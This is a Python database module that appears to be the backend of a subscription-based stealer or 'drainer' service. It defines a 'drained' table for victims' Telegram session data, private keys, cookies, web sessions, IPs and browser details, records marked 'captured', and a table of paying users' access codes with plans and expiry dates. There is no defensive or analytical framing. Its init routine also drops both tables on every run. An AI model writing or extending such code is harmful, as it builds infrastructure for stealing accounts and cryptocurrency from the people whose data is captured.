# language: Python, file: db.py
import os, time, asyncpg

DB_URL = os.environ.get("DATABASE_URL", "").replace("postgres://", "postgresql://")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))

async def get_db():
    if not DB_URL: return None
    return await asyncpg.connect(DB_URL)

async def init():
    if not DB_URL: return
    conn = await get_db()
    await conn.execute("DROP TABLE IF EXISTS drained;")
    await conn.execute("DROP TABLE IF EXISTS user_codes;")
    await conn.execute("""
        CREATE TABLE IF NOT EXISTS user_codes(
            user_id BIGINT PRIMARY KEY,
            code TEXT UNIQUE,
            plan TEXT,
            expires REAL
        );
        CREATE TABLE IF NOT EXISTS drained(
            id SERIAL PRIMARY KEY, ts REAL,
            ip TEXT, ua TEXT, path TEXT, 
            tdata TEXT, private_keys TEXT, cookies TEXT, 
            web_session TEXT, os TEXT, browser TEXT, user_id BIGINT,
            status TEXT
        );
    """)
    await conn.close()

async def bind_code(code: str, uid: int, plan: str, days: int):
    if not DB_URL: return
    conn = await get_db()
    expires = time.time() + days * 86400
    await conn.execute("DELETE FROM user_codes WHERE user_id=$1 OR code=$2", uid, code)
    await conn.execute("INSERT INTO user_codes(user_id, code, plan, expires) VALUES($1, $2, $3, $4)", uid, code, plan, expires)
    await conn.close()

async def get_user_by_code(code: str):
    if not DB_URL: return None
    conn = await get_db()
    row = await conn.fetchrow("SELECT user_id, expires FROM user_codes WHERE code=$1", code)
    await conn.close()
    if row and row["expires"] > time.time(): return row["user_id"]
    return None

async def get_code_by_user(uid: int):
    if not DB_URL: return None
    conn = await get_db()
    row = await conn.fetchrow("SELECT code FROM user_codes WHERE user_id=$1 AND expires > $2", uid, time.time())
    await conn.close()
    return row["code"] if row else None

async def add_drained(rec: dict):
    if not DB_URL: return
    conn = await get_db()
    await conn.execute(
        "INSERT INTO drained(ts,ip,ua,path,tdata,private_keys,cookies,web_session,os,browser,user_id,status) VALUES($1,$2,$3,$4,$5,$6,$7,$8,$9,$10,$11,$12)",
        rec["ts"], rec["ip"], rec["ua"], rec["path"], rec["tdata"], rec["private_keys"], rec["cookies"], rec["web_session"], rec["os"], rec["browser"], rec["user_id"], rec.get("status", "captured"))
    await conn.close()

async def list_drained(uid: int = None):
    if not DB_URL: return []
    conn = await get_db()
    if uid:
        rows = await conn.fetch("SELECT * FROM drained WHERE user_id=$1 ORDER BY id DESC", uid)
    else:
        rows = await conn.fetch("SELECT * FROM drained ORDER BY id DESC")
    await conn.close()
    return [dict(r) for r in rows]

async def update_status(item_id: int, status: str):
    if not DB_URL: return
    conn = await get_db()
    await conn.execute("UPDATE drained SET status=$1 WHERE id=$2", status, item_id)
    await conn.close()

async def get_pending_drained():
    if not DB_URL: return []
    conn = await get_db()
    rows = await conn.fetch("SELECT * FROM drained WHERE status='captured' ORDER BY id ASC")
    await conn.close()
    return [dict(r) for r in rows]
